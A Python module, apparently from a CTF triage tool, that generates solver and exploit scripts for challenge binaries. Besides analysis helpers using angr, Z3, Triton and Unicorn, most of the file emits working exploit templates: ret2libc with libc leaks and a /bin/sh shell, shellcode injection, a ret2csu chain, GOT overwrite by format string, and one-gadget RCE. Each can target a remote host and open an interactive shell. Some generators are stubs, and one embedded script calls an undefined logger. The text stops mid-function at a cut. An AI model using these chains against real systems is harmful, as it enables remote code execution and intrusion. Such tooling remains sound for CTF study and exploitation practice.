import logging
import os
import re
from pathlib import Path

from triage_web import flagfmt
from triage_web.autopwn.runner import run_script

log = logging.getLogger("triage-web")

SOLVER_LIST = [
    {"id": "angr_find_flag", "name": "Find flag (angr)"},
    {"id": "triton_solve_flag", "name": "Concolic solve (Triton)"},
    {"id": "unicorn_emulate_func", "name": "Emulate one function (Unicorn)"},
    {"id": "z3_constraint_solve", "name": "Constraint solve (Z3)"},
    {"id": "static_string_reconstruct", "name": "Rebuild strings (static)"},
    {"id": "overflow_exploit", "name": "ret2win / BOF"},
    {"id": "ret2libc", "name": "ret2libc"},
    {"id": "rop_execve_chain", "name": "ROP execve chain"},
    {"id": "shellcode_exploit", "name": "Shellcode injection"},
    {"id": "format_string_exploit", "name": "Format string write"},
    {"id": "ret2csu_chain", "name": "ret2csu gadget chain"},
    {"id": "got_overwrite", "name": "GOT overwrite"},
    {"id": "one_gadget_rce", "name": "One-gadget RCE"},
    {"id": "srop_chain", "name": "SROP chain"},
    {"id": "stack_pivot", "name": "Stack pivot (staged chain)"},
    {"id": "heap_menu_tcache", "name": "Heap tcache poisoning (menu)"},
    {"id": "partial_overwrite", "name": "Partial overwrite (tiny BOF)"},
]

SOLVER_TIMEOUT = 120


def _common(path: str) -> str:
    return f"import sys\nimport subprocess\nBINARY = {path!r}\n\n"


def _offset_line(overflow_offset: int | None) -> str:
    if overflow_offset is not None:
        return f"OFFSET  = {overflow_offset}  # recovered from analysis.overflow_sites()\n"
    return "OFFSET  = 64  # fallback guess - verify with a De Bruijn/cyclic pattern before running\n"


def _angr_find(
    path: str, bits: int, arch: str = "", pop_rdi: int | None = None, overflow_offset: int | None = None
) -> str:
    return (
        f"{_common(path)}"
        f"import angr\n"
        f"try:\n"
        f"    import claripy\n"
        f"except ImportError:\n"
        f"    claripy = angr.claripy  # angr>=10 vendors claripy, no standalone package to match\n\n"
        f"proj = angr.Project(BINARY, auto_load_libs=False)\n"
        f"state = proj.factory.entry_state()\n"
        f"simgr = proj.factory.simulation_manager(state)\n"
        f'simgr.explore(find=lambda s: {flagfmt._angr_prefix_scan()}b"flag" in s.posix.dumps(1) or b"Correct" in s.posix.dumps(1))\n'
        f"if simgr.found:\n"
        f"    print(simgr.found[0].posix.dumps(0))\n"
        f"else:\n"
        f'    print("No solution found")\n'
    )


def _z3_constraint(
    path: str, bits: int, arch: str = "", pop_rdi: int | None = None, overflow_offset: int | None = None
) -> str:
    return (
        f"{_common(path)}"
        f"import z3\n\n"
        f"solver = z3.Solver()\n"
        f"flag_len = 32\n"
        f'flag = [z3.BitVec("f_" + str(i), 8) for i in range(flag_len)]\n'
        f"for c in flag:\n"
        f"    solver.add(c >= 0x20, c <= 0x7e)\n"
        f"if solver.check() == z3.sat:\n"
        f"    m = solver.model()\n"
        f'    print("".join(chr(m[f].as_long()) for f in flag))\n'
        f"else:\n"
        f'    print("unsat")\n'
    )


_STATIC_RECONSTRUCT_BODY = r'''
# Recover strings the binary builds at runtime via immediate MOV writes
# (e.g. `mov dword [rbp-0x20], 0x67616c66`). Disassembles only executable
# sections and resets state at every call/ret so writes from different
# functions are not merged into one garbage blob.
import re

from capstone import CS_ARCH_X86, CS_MODE_32, CS_MODE_64, Cs

BITS = __BITS__
md = Cs(CS_ARCH_X86, CS_MODE_64 if BITS == 64 else CS_MODE_32)

_SIZE_KW = {"byte": 1, "word": 2, "dword": 4, "qword": 8}
_MEM_RE = re.compile(r"\[\s*([a-z][a-z0-9]*)\s*(?:([+-])\s*(0x[0-9a-fA-F]+|\d+)\s*)?\]")


def code_sections(buf):
    """(vaddr, bytes) for each executable section; whole file if lief is absent."""
    try:
        import lief

        parsed = lief.parse(BINARY)
        out = [
            (int(s.virtual_address), bytes(s.content))
            for s in getattr(parsed, "sections", [])
            if "EXECINSTR" in str(getattr(s, "flags", "")) or s.name == ".text"
        ]
        if out:
            return out
    except Exception:
        log.debug("lief parse failed; falling back to whole-file exec sections")
    return [(0, buf)]


def runs(by_off):
    """{off: byte} -> maximal contiguous byte runs."""
    groups, cur, last = [], [], None
    for off in sorted(by_off):
        if last is not None and off != last + 1:
            groups.append(bytes(cur))
            cur = []
        cur.append(by_off[off])
        last = off
    if cur:
        groups.append(bytes(cur))
    return groups


def printable(bs):
    s = bs.split(b"\x00", 1)[0]
    return s.decode("latin1") if len(s) >= 4 and all(32 <= c < 127 for c in s) else None


def harvest(by_off):
    return [p for r in runs(by_off) if (p := printable(r))]


with open(BINARY, "rb") as f:
    buf = f.read()

found = []
for base, data in code_sections(buf):
    regs = {}
    mem = {}  # base_reg -> {offset: byte}
    for insn in md.disasm(data, base):
        mn = insn.mnemonic
        if mn in ("ret", "retn", "retf", "call"):  # function / call boundary
            for m in mem.values():
                found += harvest(m)
            regs, mem = {}, {}
            continue
        if mn not in ("mov", "movabs"):
            continue
        parts = [p.strip() for p in insn.op_str.split(",", 1)]
        if len(parts) != 2:
            continue
        dst, src = parts
        # Any write to a bare register invalidates a string keyed on it
        # (e.g. `add eax, edx` / `mov eax, [ebp-8]` between two buffers).
        dst_reg = dst if re.fullmatch(r"[a-z][a-z0-9]*", dst) else None
        if dst_reg and dst_reg in mem:
            found += harvest(mem.pop(dst_reg))

        if src.startswith(("0x", "-0x")) or src.lstrip("-").isdigit():
            val = int(src, 0)
        else:
            val = regs.get(src)
        if val is None:
            regs.pop(dst_reg, None)
            continue
        if dst_reg:  # mov reg, imm -> remember the immediate
            regs[dst_reg] = val
            continue
        mo = _MEM_RE.search(dst)
        if not mo:
            continue
        base_reg = mo.group(1)
        off = int(mo.group(3), 0) * (-1 if mo.group(2) == "-" else 1) if mo.group(3) else 0
        size = _SIZE_KW.get(dst.split()[0], 8 if mn == "movabs" else 4)  # "dword ptr [..]" -> 4
        slot = mem.setdefault(base_reg, {})
        for i in range(size):
            slot[off + i] = (val >> (8 * i)) & 0xFF
    for m in mem.values():
        found += harvest(m)

if found:
    for s in dict.fromkeys(found):  # de-dup, preserve order
        mark = "   <-- looks like a flag" if re.search(r"__FLAG_PREFIX_ALT__flag|ctf|\{.*\}", s, re.I) else ""
        print(repr(s) + mark)
else:
    print("No reconstructable immediate-write strings found")
'''


def _static_reconstruct(
    path: str, bits: int, arch: str, pop_rdi: int | None = None, overflow_offset: int | None = None
) -> str:
    body = _STATIC_RECONSTRUCT_BODY.replace("__BITS__", str(bits))
    pfx = flagfmt.prefix_bytes(flagfmt.load())
    # The active format's prefix joins the "looks like a flag" regex first.
    alt = f"{re.escape(pfx.decode('utf-8', 'replace'))}|" if pfx else ""
    return _common(path) + body.replace("__FLAG_PREFIX_ALT__", alt)


def _overflow_exploit(
    path: str, bits: int, arch: str, pop_rdi: int | None = None, overflow_offset: int | None = None
) -> str:
    return (
        f"{_common(path)}"
        f"from pwn import *\n\n"
        f"elf = ELF(BINARY)\n"
        f'win = elf.symbols.get("win") or elf.symbols.get("flag") or 0\n'
        f"if win:\n"
        f'    print(f"win() @ 0x{{win:x}}")\n'
        f"else:\n"
        f'    print("No win/flag symbol found")\n'
    )


def _rop_execve(path: str, bits: int, arch: str, pop_rdi: int | None = None, overflow_offset: int | None = None) -> str:
    return (
        f"{_common(path)}"
        f"from pwn import *\n\n"
        f"elf = ELF(BINARY)\n"
        f"rop = ROP(elf)\n"
        f"try:\n"
        f'    pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]\n'
        f'    print(f"pop rdi; ret @ 0x{{pop_rdi:x}}")\n'
        f"except:\n"
        f'    print("pop rdi gadget not found")\n'
    )


def _format_string(
    path: str,
    bits: int,
    arch: str,
    pop_rdi: int | None = None,
    overflow_offset: int | None = None,
    fmt_offset: int | None = None,
) -> str:
    if fmt_offset is not None:
        fmt_line = f"FMT_OFFSET = {fmt_offset}  # recovered by the fmt probe - the sweep below is skipped\n"
    else:
        fmt_line = "FMT_OFFSET = 0  # 0 = the sweep below discovers it at runtime\n"
    return (
        f"{_common(path)}"
        f"from pwn import *\n"
        f"import re\n\n"
        f"elf = ELF(BINARY, checksec=False)\n"
        f'context.log_level = "info"\n\n'
        f"# fmt-arg offset: which %N$p lands on our own payload (64-bit targets)\n"
        f"{fmt_line}"
        f'MARKER = b"AAAABBBB"  # our calling card - its qword shows up in the leak\n'
        f"MARKER_QWORD = u64(MARKER)\n"
        f"# Bounded sweep discipline (mirrors the autopwn fmt emitter): the format\n"
        f"# string is often copied into a small stack buffer before the printf call,\n"
        f"# and a long %p chain can overflow that buffer and crash the process before\n"
        f"# stdio flushes. 16 indexed conversions fit where the real payload must.\n"
        f'PROBE = MARKER + b".".join(b"%%%d$p" % i for i in range(1, 17))\n\n'
        f"def run_probe(use_argv):\n"
        f"    p = process([elf.path, PROBE] if use_argv else elf.path)\n"
        f"    try:\n"
        f"        if not use_argv:\n"
        f"            p.sendline(PROBE)\n"
        f"        return p.recvall(timeout=5)\n"
        f"    except (EOFError, OSError):\n"
        f'        return b""\n'
        f"    finally:\n"
        f"        p.close()\n\n"
        f"def find_fmt_offset():\n"
        f"    for use_argv in (False, True):\n"
        f'        chan = "argv" if use_argv else "stdin"\n'
        f'        for n, field in enumerate(run_probe(use_argv).split(b"."), start=1):\n'
        f"            field = field.strip()\n"
        f'            if not field.startswith(b"0x"):\n'
        f"                continue\n"
        f"            try:\n"
        f"                val = int(field, 16)\n"
        f"            except ValueError:\n"
        f"                continue\n"
        f"            if val == MARKER_QWORD:\n"
        f'                print(f"[+] fmt-arg offset {{n}} via {{chan}}")\n'
        f"                return n\n"
        f'        print("[-] marker not in the " + chan + " leak")\n'
        f'    print("[!] no marker anywhere - the buffer may be unaligned; bisect %N$p by hand")\n'
        f"    return 0\n\n"
        f'TARGET_FUNC = "printf"  # GOT slot to overwrite - a function the program still calls\n'
        f'REDIRECT_TO = elf.symbols.get("win") or elf.symbols.get("system") or 0\n\n'
        f"def write_stage(io, offset):\n"
        f'    assert REDIRECT_TO, "no win/system symbol - fill REDIRECT_TO by hand"\n'
        f"    payload = fmtstr_payload(offset, {{elf.got[TARGET_FUNC]: REDIRECT_TO}})\n"
        f'    print(f"[*] writing {{hex(REDIRECT_TO)}} into {{TARGET_FUNC}}@got ({{len(payload)}} bytes)")\n'
        f"    io.sendline(payload)\n\n"
        f"def main():\n"
        f"    offset = FMT_OFFSET or find_fmt_offset()\n"
        f"    if args.WRITE:\n"
        f"        io = process(elf.path)\n"
        f"        write_stage(io, offset or 6)\n"
        f'        print(io.recvall(timeout=5).decode(errors="replace"))\n'
        f"        io.close()\n\n"
        f"main()\n"
    )


def _ret2libc(path: str, bits: int, arch: str, pop_rdi: int | None = None, overflow_offset: int | None = None) -> str:
    if pop_rdi is not None:
        pop_rdi_block = f"POP_RDI = {hex(pop_rdi)}  # recovered by ROPEngine.scan()\n"
    else:
        pop_rdi_block = (
            "rop = ROP(elf)\n"
            "try:\n"
            '    POP_RDI = rop.find_gadget(["pop rdi", "ret"])[0]\n'
            "except (IndexError, TypeError):\n"
            '    raise SystemExit("pop rdi; ret gadget not found - supply POP_RDI manually")\n'
        )
    return (
        f"{_common(path)}"
        f"from pwn import *\n\n"
        f"elf = context.binary = ELF(BINARY, checksec=False)\n"
        f'context.log_level = "info"\n\n'
        f"# libc identity: the exact libc the target runs - the challenge bundle or a\n"
        f"# companion artifact (a staged companion appears as COMPANIONS at the top of\n"
        f"# this script). A distro path only matches a local same-distro run.\n"
        f'LIBC_PATH = os.environ.get("LIBC_PATH") or "./libc.so.6"\n'
        f"if not os.path.exists(LIBC_PATH):\n"
        f'    raise SystemExit(f"no libc at {{LIBC_PATH}} - drop the challenge libc next to this script or set LIBC_PATH")\n'
        f"libc = ELF(LIBC_PATH, checksec=False)\n\n"
        f"{pop_rdi_block}"
        f"{_offset_line(overflow_offset)}"
        f'SECOND_FN = "gets"  # any second resolved import (read/gets/write) - two leaks pin the libc build\n\n'
        f"# movaps stack alignment: system() runs SSE instructions that fault when\n"
        f"# rsp % 16 != 0 at entry. The leak chain's slot count fixes that parity:\n"
        f"# re-entering main() at rsp == buf_frame + 8 + 8*slots preserves it through\n"
        f"# stage 2, so a movaps crash inside do_system means the parity is wrong -\n"
        f"# pad stage 2 with one bare ret (RET_GADGET) to shift rsp by 8.\n"
        f"RET_GADGET = 0x0  # a `ret` gadget address; included in the chain only when non-zero\n\n"
        f"def conn():\n"
        f"    return remote(TARGET_HOST, TARGET_PORT) if args.REMOTE else process(elf.path)\n\n"
        f"def stage1_leak(io):\n"
        f"    # ret2plt leak of two resolved GOT entries: one symbol's low 12 bits\n"
        f"    # match dozens of libc builds, two pin the exact file. Then re-enter\n"
        f"    # main() to replay the overflow for stage 2.\n"
        f'    payload  = b"A" * OFFSET\n'
        f'    payload += p64(POP_RDI) + p64(elf.got["puts"]) + p64(elf.plt["puts"])\n'
        f"    payload += p64(POP_RDI) + p64(elf.got[SECOND_FN]) + p64(elf.plt[SECOND_FN])\n"
        f'    payload += p64(elf.sym["main"])\n'
        f'    io.sendlineafter(b"> ", payload)\n'
        f'    leak = u64(io.recvline().strip().ljust(8, b"\\\\x00"))\n'
        f'    libc.address = leak - libc.sym["puts"]\n'
        f'    log.success(f"libc @ {{hex(libc.address)}}")\n'
        f'    leak2 = u64(io.recvline().strip().ljust(8, b"\\\\x00"))\n'
        f"    if leak2 - libc.sym[SECOND_FN] != libc.address:\n"
        f'        log.warning("second leak contradicts the first - wrong libc build?")\n\n'
        f"def stage2_shell(io):\n"
        f'    bin_sh  = next(libc.search(b"/bin/sh\\\\x00"))\n'
        f'    payload  = b"A" * OFFSET\n'
        f"    if RET_GADGET:\n"
        f"        payload += p64(RET_GADGET)\n"
        f"    payload += p64(POP_RDI) + p64(bin_sh)\n"
        f'    payload += p64(libc.sym["system"])\n'
        f'    io.sendlineafter(b"> ", payload)\n\n'
        f"def exploit():\n"
        f"    io = conn()\n"
        f"    stage1_leak(io)\n"
        f"    stage2_shell(io)\n"
        f"    if sys.stdin.isatty():\n"
        f"        io.interactive()\n"
        f"    else:\n"
        f"        print(io.recvall(timeout=5).decode(errors='replace'))\n"
        f"        io.close()\n\n"
        f"exploit()\n"
    )


def _shellcode_exploit(
    path: str, bits: int, arch: str, pop_rdi: int | None = None, overflow_offset: int | None = None
) -> str:
    return (
        f"{_common(path)}"
        f"from pwn import *\n\n"
        f"elf = context.binary = ELF(BINARY, checksec=False)\n"
        f"context.bits  = {bits}\n"
        f'context.log_level = "info"\n\n'
        f"sc = asm(shellcraft.sh())\n"
        f'log.info(f"shellcode {{len(sc)}} bytes")\n'
        f"{_offset_line(overflow_offset)}"
        f"BUF_ADDR = 0xdeadbeef  # leaked stack-buffer address for the payload - cannot be known statically (ASLR)\n\n"
        f"def conn():\n"
        f"    return remote(TARGET_HOST, TARGET_PORT) if args.REMOTE else process(elf.path)\n\n"
        f"def exploit():\n"
        f"    io = conn()\n"
        f'    io.recvuntil(b"> ", timeout=2)\n'
        f'    nop  = b"\\\\x90" * max(0, OFFSET - len(sc))\n'
        f'    payload = nop + sc + b"A" * max(0, OFFSET - len(nop) - len(sc))\n'
        f"    payload += p64(BUF_ADDR)\n"
        f"    io.sendline(payload)\n"
        f"    if sys.stdin.isatty():\n"
        f"        io.interactive()\n"
        f"    else:\n"
        f"        print(io.recvall(timeout=5).decode(errors='replace'))\n"
        f"        io.close()\n\n"
        f"exploit()\n"
    )


def _triton_solve_flag(
    path: str, bits: int, arch: str, pop_rdi: int | None = None, overflow_offset: int | None = None
) -> str:
    return (
        f"{_common(path)}"
        f"from triton import TritonContext, ARCH, Instruction, MemoryAccess, MODE\n"
        f"import lief\n\n"
        f"# ── config: fill these in from the Disassembly or Decompiler panel ──\n"
        f"CHECK_ADDR   = 0x0            # address of the function that validates input\n"
        f"INPUT_ADDR   = 0x404000      # a writable buffer the function reads its input from\n"
        f"INPUT_LEN    = 32            # guessed flag length\n"
        f'SUCCESS_ADDR = 0x0           # an address only reached on "Correct!" (e.g. the puts call)\n'
        f"FAIL_ADDR    = 0x0           # an address only reached on failure (optional)\n\n"
        f"ctx = TritonContext(ARCH.X86_64 if {bits} == 64 else ARCH.X86)\n"
        f"ctx.setMode(MODE.ALIGNED_MEMORY, True)\n"
        f"ctx.setMode(MODE.CONSTANT_FOLDING, True)\n\n"
        f"# map the binary image so call targets / rodata resolve\n"
        f"bin_ = lief.parse(BINARY)\n"
        f'for seg in getattr(bin_, "segments", []):\n'
        f"    if int(seg.virtual_size) and list(seg.content):\n"
        f"        ctx.setConcreteMemoryAreaValue(int(seg.virtual_address), bytes(seg.content))\n\n"
        f"sp = 0x7fffff00\n"
        f"ctx.setConcreteRegisterValue(ctx.registers.rsp if {bits}==64 else ctx.registers.esp, sp)\n"
        f"ctx.setConcreteRegisterValue(ctx.registers.rbp if {bits}==64 else ctx.registers.ebp, sp)\n\n"
        f"# symbolise the input buffer\n"
        f"for i in range(INPUT_LEN):\n"
        f"    ctx.setConcreteMemoryValue(MemoryAccess(INPUT_ADDR + i, 1), 0x41)\n"
        f'    ctx.symbolizeMemory(MemoryAccess(INPUT_ADDR + i, 1), f"flag_{{i}}")\n\n'
        f"# common calling convention: first arg -> rdi/[esp+4] points at the buffer\n"
        f"if {bits} == 64:\n"
        f"    ctx.setConcreteRegisterValue(ctx.registers.rdi, INPUT_ADDR)\n"
        f"else:\n"
        f"    ctx.setConcreteMemoryValue(MemoryAccess(sp + 4, 4), INPUT_ADDR)\n\n"
        f"pc = CHECK_ADDR\n"
        f'assert pc, "set CHECK_ADDR first"\n'
        f"ctx.setConcreteRegisterValue(ctx.registers.rip if {bits}==64 else ctx.registers.eip, pc)\n\n"
        f"for _ in range(200000):\n"
        f"    opc = ctx.getConcreteMemoryAreaValue(pc, 16)\n"
        f"    inst = Instruction(pc, opc)\n"
        f"    ctx.processing(inst)\n"
        f"    pc = ctx.getConcreteRegisterValue(ctx.registers.rip if {bits}==64 else ctx.registers.eip)\n"
        f"    if SUCCESS_ADDR and pc == SUCCESS_ADDR:\n"
        f"        break\n"
        f"    if FAIL_ADDR and pc == FAIL_ADDR:\n"
        f'        print("hit FAIL_ADDR before SUCCESS: the concrete path is wrong."); \\\n'
        f'        print("Flip the offending branch: negate its predicate in `cond` below."); break\n'
        f"    if pc == 0:\n"
        f"        break\n\n"
        f"# conjunction of every branch actually taken -> ask for an input model\n"
        f"cond  = ctx.getPathPredicate()\n"
        f"model = ctx.getModel(cond)\n"
        f"out = bytearray(INPUT_LEN)\n"
        f"for sym_id, sm in model.items():\n"
        f'    alias = ctx.getSymbolicVariable(sym_id).getAlias()   # "flag_<i>"\n'
        f'    out[int(alias.split("_")[1])] = sm.getValue() & 0xff\n'
        f'print("candidate input:", bytes(out))\n'
    )


def _unicorn_emulate_func(
    path: str, bits: int, arch: str, pop_rdi: int | None = None, overflow_offset: int | None = None
) -> str:
    return (
        f"{_common(path)}"
        f"from unicorn import *\n"
        f"from unicorn.x86_const import *\n"
        f"import lief\n\n"
        f"FUNC_ADDR = 0x0        # function to run (from the Functions panel)\n"
        f"ARG1 = 0x600000        # e.g. pointer to an input/output buffer you allocate below\n"
        f"ARG2 = 0               # second arg (length, key, ...)\n"
        f"OUT_ADDR, OUT_LEN = ARG1, 64\n"
        f'INPUT_BYTES = b"INPUT-GOES-HERE\\x00"  # bytes written to ARG1 before emulation\n'
        f"                        # set to the target function's real expected input\n\n"
        f"BITS = {bits}\n"
        f"uc = Uc(UC_ARCH_X86, UC_MODE_64 if BITS == 64 else UC_MODE_32)\n\n"
        f"bin_ = lief.parse(BINARY)\n"
        f"PAGE = 0x1000\n"
        f"def mapseg(base, data):\n"
        f"    a = base & ~(PAGE-1); sz = ((len(data) + (base - a) + PAGE) // PAGE) * PAGE\n"
        f"    try: uc.mem_map(a, sz)\n"
        f"    except UcError: pass\n"
        f"    uc.mem_write(base, bytes(data))\n"
        f'for seg in getattr(bin_, "segments", []):\n'
        f"    if list(seg.content):\n"
        f"        mapseg(int(seg.virtual_address), bytes(seg.content))\n\n"
        f"STACK = 0x7f000000; uc.mem_map(STACK - 0x100000, 0x200000)\n"
        f"sp = STACK\n"
        f"uc.mem_map(0x600000, 0x10000)              # scratch buffer region\n"
        f"uc.mem_write(ARG1, INPUT_BYTES)\n\n"
        f"RET_MAGIC = 0x1337000\n"
        f"if BITS == 64:\n"
        f"    uc.reg_write(UC_X86_REG_RSP, sp); uc.reg_write(UC_X86_REG_RBP, sp)\n"
        f"    uc.reg_write(UC_X86_REG_RDI, ARG1); uc.reg_write(UC_X86_REG_RSI, ARG2)\n"
        f'    uc.mem_write(sp, RET_MAGIC.to_bytes(8, "little"))\n'
        f"else:\n"
        f"    uc.reg_write(UC_X86_REG_ESP, sp); uc.reg_write(UC_X86_REG_EBP, sp)\n"
        f'    uc.mem_write(sp, RET_MAGIC.to_bytes(4, "little"))\n'
        f'    uc.mem_write(sp + 4, ARG1.to_bytes(4, "little"))\n'
        f'    uc.mem_write(sp + 8, ARG2.to_bytes(4, "little"))\n\n'
        f"try:\n"
        f"    uc.emu_start(FUNC_ADDR, RET_MAGIC)\n"
        f"except UcError as e:\n"
        f'    print("emulation stopped:", e)\n\n'
        f"rv = uc.reg_read(UC_X86_REG_RAX if BITS == 64 else UC_X86_REG_EAX)\n"
        f'print("return value:", hex(rv))\n'
        f'print("output region:", uc.mem_read(OUT_ADDR, OUT_LEN))\n'
    )


def _ret2csu(path: str, bits: int, arch: str, pop_rdi: int | None = None, overflow_offset: int | None = None) -> str:
    return (
        f"{_common(path)}"
        f"from pwn import *\n\n"
        f"elf = context.binary = ELF(BINARY, checksec=False)\n"
        f'context.log_level = "info"\n\n'
        f"# The classic __libc_csu_init gadget pair, as gcc encodes it. Byte-pattern\n"
        f"# search over the executable segments instead of a fixed +0x1a offset from\n"
        f"# the pop gadget: the arithmetic breaks whenever a toolchain orders the two\n"
        f"# blocks differently, while the bytes are stable across gcc builds.\n"
        f'CSU_POP = b"\\x5b\\x5d\\x41\\x5c\\x41\\x5d\\x41\\x5e\\x41\\x5f\\xc3"\n'
        f"#   pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret\n"
        f"CSU_CALL = (\n"
        f'    b"\\x4c\\x89\\xea\\x4c\\x89\\xf6\\x44\\x89\\xff\\x41\\xff\\x14\\xdc"\n'
        f'    b"\\x48\\x83\\xc4\\x08\\x5b\\x5d\\x41\\x5c\\x41\\x5d\\x41\\x5e\\x41\\x5f\\xc3"\n'
        f")\n"
        f"#   mov rdx, r13; mov rsi, r14; mov edi, r15d; call [r12+rbx*8];\n"
        f"#   add rsp, 8; pop rbx; pop rbp; pop r12..r15; ret\n\n"
        f"exec_ranges = [\n"
        f"    (s.header.p_vaddr, s.header.p_vaddr + s.header.p_filesz)\n"
        f"    for s in elf.segments\n"
        f"    if s.header.p_flags & 1\n"
        f"]\n\n"
        f"def find_in_exec(pat):\n"
        f"    for va in elf.search(pat):\n"
        f"        if any(lo <= va < hi for lo, hi in exec_ranges):\n"
        f"            return va\n"
        f"    return None\n\n"
        f"POP_GADGET = find_in_exec(CSU_POP)\n"
        f"CALL_GADGET = find_in_exec(CSU_CALL)\n"
        f"if POP_GADGET is None or CALL_GADGET is None:\n"
        f'    raise SystemExit("__libc_csu_init gadget pair not found - stripped or non-gcc codegen")\n'
        f'CALL_FUNC = "read"  # a GOT entry already resolved to a real libc function - call [r12+rbx*8] reaches it\n'
        f"CALL_TARGET = elf.got[CALL_FUNC]\n"
        f"{_offset_line(overflow_offset)}"
        f"def conn():\n"
        f"    return remote(TARGET_HOST, TARGET_PORT) if args.REMOTE else process(elf.path)\n\n"
        f"def exploit():\n"
        f"    io = conn()\n"
        f'    payload  = b"A" * OFFSET\n'
        f"    payload += p64(POP_GADGET)\n"
        f"    payload += p64(0)              # rbx - call [r12 + rbx*8] must land on rbx=0\n"
        f"    payload += p64(1)              # rbp - the classic padding; 1 skips the gadget internal repeat\n"
        f"    payload += p64(CALL_TARGET)    # r12 - dereferenced by call [r12 + rbx*8]\n"
        f"    payload += p64(0)              # r13 -> rdx (arg3)\n"
        f"    payload += p64(0)              # r14 -> rsi (arg2)\n"
        f"    payload += p64(0)              # r15 -> edi (arg1, truncated to 32 bits by the gadget)\n"
        f"    payload += p64(CALL_GADGET)\n"
        f"    payload += p64(0xdeadbeef) * 7  # the call gadget epilogue: add rsp, 8 + six pops + ret\n"
        f"    # GOT-leak variant: set the r15 slot to CALL_TARGET as well and the called\n"
        f"    # function prints the libc pointer stored at that GOT address\n"
        f'    io.sendlineafter(b"> ", payload)\n'
        f"    if sys.stdin.isatty():\n"
        f"        io.interactive()\n"
        f"    else:\n"
        f"        print(io.recvall(timeout=5).decode(errors='replace'))\n"
        f"        io.close()\n\n"
        f"exploit()\n"
    )


def _got_overwrite(
    path: str,
    bits: int,
    arch: str,
    pop_rdi: int | None = None,
    overflow_offset: int | None = None,
    fmt_offset: int | None = None,
) -> str:
    if fmt_offset is not None:
        fmt_line = f"FMT_OFFSET = {fmt_offset}  # recovered by the fmt probe - the sweep is skipped\n"
    else:
        fmt_line = "FMT_OFFSET = 0  # 0 = the %p sweep below discovers it at runtime\n"
    return (
        f"{_common(path)}"
        f"from pwn import *\n\n"
        f"elf = context.binary = ELF(BINARY, checksec=False)\n"
        f'context.log_level = "info"\n\n'
        f'TARGET_FUNC = "atoi"  # a function the program still calls after our write - its GOT entry is the hijack point\n'
        f'REDIRECT_TO = elf.symbols.get("win") or elf.symbols.get("system") or 0\n'
        f'assert REDIRECT_TO, "no win()/system - point REDIRECT_TO at your own target"\n'
        f'MARKER = b"AAAABBBB"  # our calling card - its qword shows up in the sweep echo\n'
        f"MARKER_QWORD = u64(MARKER)\n"
        f"{fmt_line}"
        f"def conn():\n"
        f"    return remote(TARGET_HOST, TARGET_PORT) if args.REMOTE else process(elf.path)\n\n"
        f"def sweep_fmt_offset(io):\n"
        f"    # Bounded %p sweep (same discipline as the autopwn fmt emitter): 16\n"
        f"    # indexed conversions - a long chain can overflow the small stack buffer\n"
        f"    # that holds the format string and crash before the printf flushes.\n"
        f'    probe = MARKER + b".".join(b"%%%d$p" % i for i in range(1, 17))\n'
        f'    io.sendlineafter(b"> ", probe)\n'
        f'    for n, field in enumerate(io.recvrepeat(2).split(b"."), start=1):\n'
        f"        field = field.strip()\n"
        f'        if not field.startswith(b"0x"):\n'
        f"            continue\n"
        f"        try:\n"
        f"            val = int(field, 16)\n"
        f"        except ValueError:\n"
        f"            continue\n"
        f"        if val == MARKER_QWORD:\n"
        f'            log.success(f"fmt-arg offset {{n}}")\n'
        f"            return n\n"
        f'    log.warning("no marker in the sweep - set FMT_OFFSET by hand")\n'
        f"    return 0\n\n"
        f"def exploit():\n"
        f"    io = conn()\n"
        f"    offset = FMT_OFFSET or sweep_fmt_offset(io) or 6\n"
        f"    got_entry = elf.got[TARGET_FUNC]\n"
        f"    payload = fmtstr_payload(offset, {{got_entry: REDIRECT_TO}})\n"
        f'    io.sendlineafter(b"> ", payload)\n'
        f"    if sys.stdin.isatty():\n"
        f"        io.interactive()\n"
        f"    else:\n"
        f"        print(io.recvall(timeout=5).decode(errors='replace'))\n"
        f"        io.close()\n\n"
        f"exploit()\n"
    )


def _one_gadget_rce(
    path: str, bits: int, arch: str, pop_rdi: int | None = None, overflow_offset: int | None = None
) -> str:
    if pop_rdi is not None:
        pop_rdi_block = f"POP_RDI = {hex(pop_rdi)}  # recovered by ROPEngine.scan()\n"
    else:
        pop_rdi_block = (
            "rop = ROP(elf)\n"
            "try:\n"
            '    POP_RDI = rop.find_gadget(["pop rdi", "ret"])[0]\n'
            "except (IndexError, TypeError):\n"
            '    raise SystemExit("pop rdi; ret gadget not found - supply POP_RDI manually")\n'
        )
    return (
        f"{_common(path)}"
        f"from pwn import *\n\n"
        f"elf = context.binary = ELF(BINARY, checksec=False)\n"
        f'context.log_level = "info"\n\n'
        f"# libc identity: the exact libc the target runs - the challenge bundle or a\n"
        f"# companion artifact (a staged companion appears as COMPANIONS at the top of\n"
        f"# this script). A distro path only matches a local same-distro run.\n"
        f'LIBC_PATH = os.environ.get("LIBC_PATH") or "./libc.so.6"\n'
        f"if not os.path.exists(LIBC_PATH):\n"
        f'    raise SystemExit(f"no libc at {{LIBC_PATH}} - drop the challenge libc next to this script or set LIBC_PATH")\n'
        f"libc = ELF(LIBC_PATH, checksec=False)\n\n"
        f"{pop_rdi_block}"
        f"{_offset_line(overflow_offset)}"
        f"# Run `one_gadget <LIBC_PATH>` against THIS libc build, then paste each\n"
        f"# candidate below. The offsets shown in comments are illustrative, not defaults:\n"
        f"#   ONE_GADGET_OFFSETS = [\n"
        f"#       0x50a37,  # constraints: rsp & 0xf == 0, rcx == NULL\n"
        f"#       0xebc85,  # constraints: [rsp+0x40] == NULL\n"
        f"#   ]\n"
        f"ONE_GADGET_OFFSETS = []\n\n"
        f'SECOND_FN = "gets"  # any second resolved import (read/gets/write) - two leaks pin the libc build\n\n'
        f"def conn():\n"
        f"    return remote(TARGET_HOST, TARGET_PORT) if args.REMOTE else process(elf.path)\n\n"
        f"def stage1_leak(io):\n"
        f"    # ret2plt leak shape (mirrors the ret2libc emitter): any second resolved\n"
        f"    # import (read/gets/write) pinpoints the libc build, then re-enter main()\n"
        f"    # to replay the overflow. If pop_rdi is unavailable, fall back to the\n"
        f"    # ret2csu gadget pair for the argument setup.\n"
        f'    payload  = b"A" * OFFSET\n'
        f'    payload += p64(POP_RDI) + p64(elf.got["puts"]) + p64(elf.plt["puts"])\n'
        f"    payload += p64(POP_RDI) + p64(elf.got[SECOND_FN]) + p64(elf.plt[SECOND_FN])\n"
        f'    payload += p64(elf.sym["main"])\n'
        f'    io.sendlineafter(b"> ", payload)\n'
        f'    leak = u64(io.recvline().strip().ljust(8, b"\\\\x00"))\n'
